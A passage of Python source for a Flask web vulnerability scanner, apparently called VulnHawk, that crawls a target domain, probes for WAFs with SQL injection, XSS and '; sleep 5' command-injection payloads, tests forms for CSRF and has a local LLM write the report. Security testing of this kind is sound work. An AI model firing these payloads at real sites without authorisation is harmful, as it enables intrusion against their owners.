        "' UNION SELECT NULL--",
        "<script>alert(1)</script>",
        "; sleep 5",
        "' AND SLEEP(5)--",
        "' OR benchmark(1000000,sha1('test'))"
    ]

    waf_status_codes = [403, 406, 429, 503]

    waf_headers = [
        "cloudflare", "sucuri", "imperva", "akamai", "barracuda", "f5 big-ip", "incapsula"
    ]

    async with sem:
        for payload in waf_payloads:
            test_url = url + payload
            try:
                r = await client.get(test_url, timeout=CONFIG["REQUEST_TIMEOUT"])
                if r.status_code in waf_status_codes:
                    scan_log.append(f"⚠️ WAF Block: {test_url} → {r.status_code}")
                    return {"url": test_url, "vulnerable": True, "type": "WAF Detected", "payload": payload}

                server_header = r.headers.get("Server", "").lower()
                x_powered = " ".join([v.lower() for k, v in r.headers.items() if "x-" in k.lower()])

                if any(waf in server_header for waf in waf_headers) or any(waf in x_powered for waf in waf_headers):
                    scan_log.append(f"⚠️ WAF Signature: {test_url} → {server_header}")
                    return {"url": test_url, "vulnerable": True, "type": "WAF Detected", "payload": payload}

            except Exception as e:
                scan_log.append(f"⚠️ WAF error: {test_url} → {e}")

    return None

async def test_csrf(form, sem, client):
    """
    Advanced CSRF detection:
    ✅ Checks for presence of CSRF-ish fields.
    ✅ Checks token length/randomness.
    ✅ Submits form WITHOUT token to see if server accepts.
    ✅ Also checks cookie SameSite attributes if possible.
    """
    if form["method"].upper() not in ["POST", "PUT", "PATCH"]:
        return None

    # CSRF token field names to look for
    token_keys = ["csrf", "_csrf", "_token", "csrf_token", "authenticity_token", "nonce", "token"]

    # Find any likely token field
    tokens = [name for name in form["inputs"] if name.lower() in token_keys]

    if not tokens:
        scan_log.append(f"⚠️ CSRF: No token field in {form['action']}")
        return {
            "url": form["action"],
            "vulnerable": True,
            "type": "CSRF",
            "payload": "missing_token"
        }

    # If token exists — check if it looks suspiciously static/short
    suspicious = False
    for token in tokens:
        val = form["inputs"][token]
        if not val or len(val) < 8 or not re.search(r"[A-Za-z0-9]", val):
            suspicious = True

    if suspicious:
        scan_log.append(f"⚠️ CSRF: Token looks weak or static → {form['action']}")
        return {
            "url": form["action"],
            "vulnerable": True,
            "type": "CSRF",
            "payload": "weak_token"
        }

    # Try submitting WITHOUT token(s)
    stripped_data = {
        name: "test" for name in form["inputs"]
        if name not in tokens
    }

    async with sem:
        try:
            r = await client.post(form["action"], data=stripped_data, timeout=CONFIG["REQUEST_TIMEOUT"])
            status = r.status_code

            # Heuristic: if server still 200 OK or 302 → suspicious
            if status in [200, 302]:
                # Check Set-Cookie for SameSite attribute
                cookies = r.headers.get("Set-Cookie", "")
                if "samesite" not in cookies.lower():
                    scan_log.append(f"🔥 CSRF bypass possible: {form['action']}")
                    return {
                        "url": form["action"],
                        "vulnerable": True,
                        "type": "CSRF",
                        "payload": "token_bypassed_and_samesite_missing"
                    }
                else:
                    scan_log.append(f"⚠️ CSRF: Token bypass but SameSite present → {form['action']}")
                    return {
                        "url": form["action"],
                        "vulnerable": True,
                        "type": "CSRF",
                        "payload": "token_bypassed_but_samesite_present"
                    }

        except Exception as e:
            scan_log.append(f"⚠️ CSRF test error: {form['action']} → {e}")

    return None

# --- Add these functions to your MODULES list ---
MODULES = [
    test_sqli, test_xss, test_idor, test_path_traversal,
    test_lfi, test_ssrf, test_rce, test_crlf,
    test_open_redirect, test_file_upload,
    test_host_header, test_insecure_cors,
    test_clickjacking, test_hpp,
    test_deserialization, test_cve,
    test_weak_auth, test_waf,test_csrf
]


# === BATCH ===
async def scan_batch(batch, batch_num, total_batches, forms=None):
    """
    🔍 Scans:
      1️⃣ A batch of URLs → runs all URL-based modules.
      2️⃣ Any forms → runs CSRF or other form modules.
    ✅ Saves JSON + TXT for this batch.
    """

    os.makedirs("reports/batches", exist_ok=True)

    async with httpx.AsyncClient(headers=CONFIG["HEADERS"]) as client:
        sem = asyncio.Semaphore(CONFIG["MAX_CONCURRENT"])
        results = []

        # === URL-based modules ===
        for idx, url in enumerate(batch, start=1):
            pct = (idx / len(batch)) * 100
            logging.info(f"📦 Batch {batch_num}/{total_batches} | {idx}/{len(batch)} ({pct:.1f}%) → {url}")

            for fn in MODULES:
                # Only run modules that are NOT form-only:
                if fn.__name__ == "test_csrf":
                    continue

                try:
                    res = await fn(url, sem, client)
                    if res:
                        results.append(res)
                        scan_results.append(res)
                        # Real-time vulnerability feed
                        SCAN_DATA["vulnerabilities"].append(res)
                        logging.info(f"✅ {fn.__name__} found → {res}")
                except Exception as e:
                    logging.warning(f"⚠️ {fn.__name__} failed on {url} → {e}")

                scan_status["completed_tests"] += 1

            await asyncio.sleep(random.uniform(*CONFIG["RANDOM_DELAY"]))

        # === Form-based modules ===
        if forms:
            logging.info(f"📝 Running form modules → {len(forms)} forms found")
            for form in forms:
                try:
                    res = await test_csrf(form, sem, client)
                    if res:
                        results.append(res)
                        scan_results.append(res)
                        # Real-time vulnerability feed
                        SCAN_DATA["vulnerabilities"].append(res)
                        logging.info(f"✅ CSRF found → {res}")
                except Exception as e:
                    logging.warning(f"⚠️ CSRF test error → {form['action']} → {e}")

        # === Deduplicate ===
        unique = [dict(t) for t in {tuple(sorted(d.items())) for d in results}]

        # === Save ===
        fname_json = f"reports/batches/batch_{batch_num}.json"
        fname_txt = f"reports/batches/batch_{batch_num}.txt"

        with open(fname_json, "w", encoding="utf-8") as jf:
            json.dump(unique, jf, indent=2, ensure_ascii=False)

        with open(fname_txt, "w", encoding="utf-8") as tf:
            tf.write(f"=== BATCH {batch_num}/{total_batches} ===\n")
            for r in unique:
                tf.write(f"[{r['type']}] {r['url']} → {r.get('payload', '')}\n")

        logging.info(f"✅ Batch {batch_num} complete → {fname_txt}")
        scan_status["available_reports"].append(fname_txt)

# === SCAN COORDINATOR ===
@app.route("/start_scan", methods=["POST"])
def start_scan():
    domain = request.json.get("domain", "").strip().rstrip("/")
    if domain and not domain.startswith("http"):
        domain = "http://" + domain
    login_url = request.json.get("login_url")
    username = request.json.get("username")
    password = request.json.get("password")

    start_time = time.time()
    scan_log.clear()
    scan_results.clear()
    scan_status["available_reports"].clear()
    scan_status["completed_tests"] = 0
    scan_status["phase"] = "init" # init, subdomains, crawl, scan
    scan_status["progress_override"] = 0 

    
    # Reset real-time data
    SCAN_DATA["subdomains"].clear()
    SCAN_DATA["urls"].clear()
    SCAN_DATA["vulnerabilities"].clear()

    scan_status["is_running"] = True

    # Run scan in background thread
    thread = threading.Thread(target=run_scan_process, args=(domain, login_url, username, password))
    thread.daemon = True
    thread.start()

    return jsonify({"status": "Scan started", "target": domain})

def run_scan_process(domain, login_url, username, password):
    """Executes the async scan in a separate thread."""
    global scan_log, scan_results
    
    # Create a dedicated event loop for this thread
    loop = asyncio.new_event_loop()
    asyncio.set_event_loop(loop)
    
    start_time = time.time()

    async def run():
        cookies = []
        if login_url and username and password:
            print("🔑 Performing login...")
            # Note: ensure login_and_get_cookies is defined or handled if missing
            # cookies = await login_and_get_cookies(login_url, username, password)
            pass
        
        cookie_dict = {c["name"]: c["value"] for c in cookies} if cookies else {}

        # Use new client for this run
        async with httpx.AsyncClient(headers=CONFIG["HEADERS"], cookies=cookie_dict) as client:
            sem = asyncio.Semaphore(CONFIG["MAX_CONCURRENT"])
            
            # 1. Subdomains
            scan_status["phase"] = "subdomains"
            scan_log.append(f"🔍 Starting subdomain enumeration for {domain}...")
            subs = await find_subdomains(domain, client, sem)
            scan_status["progress_override"] = 10
            
            # 2. Crawl
            scan_status["phase"] = "crawl"
            scan_log.append(f"🕸️ Crawling {domain} and {len(subs)} subdomains...")
            all_urls = []
            for d in [domain] + subs:
                urls = await crawl(d, client)
                all_urls.extend(urls)
            scan_status["progress_override"] = 30

            # 3. Vulnerability Scan
            scan_status["phase"] = "scan"
            param_urls = [u for u in all_urls if is_parameterized(u)]
            batches = chunkify(param_urls, BATCH_SIZE)

            scan_status["total_batches"] = len(batches)
            # Rough estimate: URLs * Modules
            scan_status["total_tests"] = len(param_urls) * (len(MODULES) - 1) if param_urls else 0

            scan_log.append(f"🚀 Starting vulnerability tests on {len(param_urls)} targets...")
            
            for idx, batch in enumerate(batches, start=1):
                await scan_batch(batch, idx, len(batches))
                
            scan_log.append("✅ Scan complete.")

    try:
        loop.run_until_complete(asyncio.wait_for(run(), timeout=CONFIG["MAX_SCAN_SECONDS"]))
    except asyncio.TimeoutError:
        scan_log.append("⏳ Scan timeout reached. Partial results saved.")
    except Exception as e:
        logging.error(f"❌ Scan error: {e}")
        scan_log.append(f"❌ Critical Scan Error: {str(e)}")
    finally:
        loop.close()

    # Finalize reports (Zip etc)
    # Note: We can leave the complex zipping logic for later or simplified here
    # For now, ensure status handles "Finished"
    scan_status["completed_tests"] = scan_status["total_tests"] # Force complete
    scan_status["is_running"] = False



@app.route("/scan_update")
def scan_update():
    """Returns real-time scan statistics and data for the dashboard."""
    # Calculate progress based on phase
    prog = 0
    if scan_status.get("phase") == "init": prog = 2
    elif scan_status.get("phase") == "subdomains": prog = 5 + (len(SCAN_DATA["subdomains"]) * 2 if len(SCAN_DATA["subdomains"]) < 5 else 10)
    elif scan_status.get("phase") == "crawl": prog = 15 + (len(SCAN_DATA["urls"]) if len(SCAN_DATA["urls"]) < 15 else 15)
    elif scan_status.get("phase") == "scan":
        base = 30
        if scan_status["total_tests"] > 0:
            calc = int((scan_status["completed_tests"] / scan_status["total_tests"] * 70))
            prog = base + calc
        else:
            prog = base

    # Cap at 99 until finished
    if prog > 99 and scan_status.get("is_running", False): prog = 99
    if not scan_status.get("is_running", False): prog = 100

    return jsonify({
        "logs": scan_log,  # Return all logs
        "progress": prog,
        "subdomains": list(SCAN_DATA["subdomains"]),
        "urls_count": len(SCAN_DATA["urls"]),
        "urls_sample": list(SCAN_DATA["urls"]),  # Send ALL URLs
        "vulns": SCAN_DATA["vulnerabilities"],
        "status": "Running" if scan_status.get("is_running", False) else "Idle/Finished"
    })

@app.route("/generate_report", methods=["POST"])
def generate_report():
    data = request.json
    scan_data = data.get("scan_data", {})
    
    # Construct a prompt for Ollama
    subdomains = scan_data.get("subdomains", [])
    vulns = scan_data.get("vulns", [])
    
    prompt = f"""
    You are a Senior Security Engineer. Analyze the following scan results and write a professional, detailed Intelligence Report in Markdown format.
    
    Target: {data.get("domain", "Unknown")}
    
    Findings Summary:
    - Subdomains Found: {len(subdomains)}
    - Total Vulnerabilities Found: {len(vulns)}
    
    Vulnerabilities List (JSON):
    {json.dumps(vulns, indent=2) if vulns else "No critical vulnerabilities found."}
    
    REPORT STRUCTURE REQUIREMENTS:
    1. Executive Summary
    2. Vulnerability Breakdown by Severity:
       - CRITICAL: List any critical issues found.
       - HIGH: List any high-risk issues found.
       - MEDIUM: List any medium-risk issues found.
       - LOW: List any low-risk issues found.
       (If a category has no findings, state "No vulnerabilities detected in this category")
    3. Risk Assessment (Overall Rating)
    4. Detailed Technical Recommendations for Remediation
    
    Categorize the vulnerabilities from the provided JSON list into these severity levels based on standard security principles (e.g., RCE is Critical, XSS is High/Medium, etc.).
    Keep it technical, structured, and professional.
    """
    
    try:
        # Synchrnous client to avoid 'Flask[async]' dependency issues
        with httpx.Client() as client:
            # Assumes Ollama is running locally on default port
            ollama_url = "http://localhost:11434/api/generate"
            payload = {
                "model": "llama3.1",  # Updated model
                "prompt": prompt,
                "stream": False
            }
            
            # Try to grab user preferred model if sent, else default
            if data.get("model"):
                payload["model"] = data.get("model")

            # Increased timeout for AI generation
            r = client.post(ollama_url, json=payload, timeout=120.0)
            
            if r.status_code == 200:
                try:
                    response_text = r.json().get("response", "Error generating response.")
                except Exception:
                    # Fallback if Ollama returns a non-JSON string
                    response_text = r.text
                return jsonify({"report": response_text})
            elif r.status_code == 404:
                return jsonify({"error": "Ollama Error: Model not found. Please run 'ollama pull llama3.1' in your terminal."}), 404
            else:
                return jsonify({"error": f"Ollama Error: {r.status_code} - {r.text}"}), 500
                
    except Exception as e:
        # Check for connection refused (Ollama not running)
        if "Connection refused" in str(e):
             return jsonify({"error": "Ollama is not running. Please run 'ollama serve' in a separate terminal."}), 500
        return jsonify({"error": str(e)}), 500

@app.route("/download_report_pdf", methods=["POST"])
def download_report_pdf():
    try:
        data = request.json if request.is_json else request.form
        report_text = data.get("report", "")
        domain = data.get("domain", "Unknown")
        
        if not report_text:
            return jsonify({"error": "No report content provided"}), 400

        # Create PDF
        pdf = FPDF()
        pdf.add_page()
        
        # Add Title
        pdf.set_font("helvetica", "B", 20)
        pdf.cell(0, 10, "Intelligence Report", ln=True, align="C")
        pdf.set_font("helvetica", "I", 12)
        pdf.cell(0, 10, f"Target: {domain}", ln=True, align="C")
        pdf.ln(10)

        # Simple Markdown parsing for the PDF
        lines = report_text.split("\n")
        for line in lines:
            line = line.strip()
            # Clean character for latin-1 compatibility to prevent UnicodeEncodeError
            line = line.encode('latin-1', 'replace').decode('latin-1')
            
            if not line:
                pdf.ln(5)
                continue
            
            if line.startswith("# "):
                pdf.set_font("helvetica", "B", 16)
                pdf.multi_cell(0, 10, line[2:])
            elif line.startswith("## "):
                pdf.set_font("helvetica", "B", 14)
                pdf.multi_cell(0, 10, line[3:])
            elif line.startswith("### "):
                pdf.set_font("helvetica", "B", 12)
                pdf.multi_cell(0, 10, line[4:])
            elif line.startswith("- ") or line.startswith("* "):
                pdf.set_font("helvetica", "", 11)
                pdf.multi_cell(0, 8, f"  * {line[2:]}")  # Use ASCII bullet
            else:
                pdf.set_font("helvetica", "", 11)
                pdf.multi_cell(0, 8, line)

        # Output to buffer
        pdf_output = pdf.output() # In fpdf2, output() returns bytes by default if no filename
        
        return Response(
            pdf_output,
            mimetype="application/pdf",
            headers={"Content-disposition": f"attachment; filename=VulnHawk_Report_{domain.replace('://', '_').replace('.', '_')}.pdf"}
        )

    except Exception as e:
        return jsonify({"error": str(e)}), 500

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=5000, debug=CONFIG["DEBUG"])